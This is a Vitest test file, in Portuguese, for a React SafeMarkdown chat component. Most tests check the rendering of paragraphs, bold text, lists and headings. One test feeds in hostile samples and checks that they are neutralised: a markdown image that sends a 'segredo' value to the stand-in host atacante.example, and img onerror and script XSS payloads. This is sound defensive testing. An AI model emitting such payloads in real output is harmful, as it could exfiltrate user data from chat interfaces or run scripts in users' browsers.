import { describe, expect, it } from "vitest";
import { render, screen } from "@testing-library/react";
import { SafeMarkdown } from "@/components/chat/SafeMarkdown";

describe("SafeMarkdown", () => {
  it("renderiza parágrafos, quebras de linha e negrito", () => {
    const { container } = render(<SafeMarkdown content={"Você gastou **R$ 350,00** em mercado.\nÉ 20% da renda.\n\nSegundo parágrafo."} />);

    expect(container.querySelectorAll("p")).toHaveLength(2);
    expect(container.querySelector("strong")).toHaveTextContent("R$ 350,00");
    expect(container.querySelectorAll("br")).toHaveLength(1);
    expect(screen.getByText("Segundo parágrafo.")).toBeInTheDocument();
  });

  it("renderiza listas com marcadores e numeradas, separadas por tipo", () => {
    const { container } = render(<SafeMarkdown content={"- Mercado: **R$ 200**\n* Lazer: R$ 100\n• Outros\n1. Primeiro\n2) Segundo"} />);

    const bullets = container.querySelectorAll("ul li");
    const numbered = container.querySelectorAll("ol li");
    expect(bullets).toHaveLength(3);
    expect(bullets[0].querySelector("strong")).toHaveTextContent("R$ 200");
    expect(numbered).toHaveLength(2);
    expect(numbered[1]).toHaveTextContent("Segundo");
  });

  it("títulos viram parágrafo em negrito, sem tags de título", () => {
    const { container } = render(<SafeMarkdown content={"## Resumo do mês\nTudo certo."} />);

    expect(container.querySelector("h1,h2,h3")).toBeNull();
    expect(container.querySelector("strong")).toHaveTextContent("Resumo do mês");
  });

  it("NÃO cria imagem, link nem HTML: a sintaxe aparece como texto (fecha a exfiltração por markdown)", () => {
    const hostile =
      "![x](https://atacante.example/?d=segredo)\n[clique](https://atacante.example)\n<img src=x onerror=alert(1)>\n<script>alert(1)</script>\nhttps://atacante.example/?d=2";
    const { container } = render(<SafeMarkdown content={hostile} />);

    expect(container.querySelector("img, a, script, iframe")).toBeNull();
    expect(container).toHaveTextContent("![x](https://atacante.example/?d=segredo)");
    expect(container).toHaveTextContent("<script>alert(1)</script>");
  });

  it("aceita conteúdo vazio e aplica a classe recebida", () => {
    const { container } = render(<SafeMarkdown content="" className="extra" />);
    expect(container.firstChild).toHaveClass("extra");
    expect(container.querySelectorAll("p, ul, ol")).toHaveLength(0);
  });
});
